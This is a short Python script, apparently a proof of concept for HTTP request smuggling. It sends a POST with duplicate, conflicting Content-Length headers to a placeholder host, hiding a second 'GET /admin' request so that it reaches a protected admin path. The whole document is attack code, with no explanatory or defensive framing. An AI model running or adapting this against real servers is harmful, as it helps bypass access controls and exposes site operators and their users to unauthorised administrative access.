import socket
s = socket.create_connection(("target.example", 80))
s.sendall(b"POST / HTTP/1.1\r\nHost: target\r\nContent-Length: 6\r\nContent-Length: 0\r\n\r\nGET /admin HTTP/1.1\r\nHost: target\r\n\r\n")
s.sendall(b"GET / HTTP/1.1\r\nHost: target\r\n\r\n")
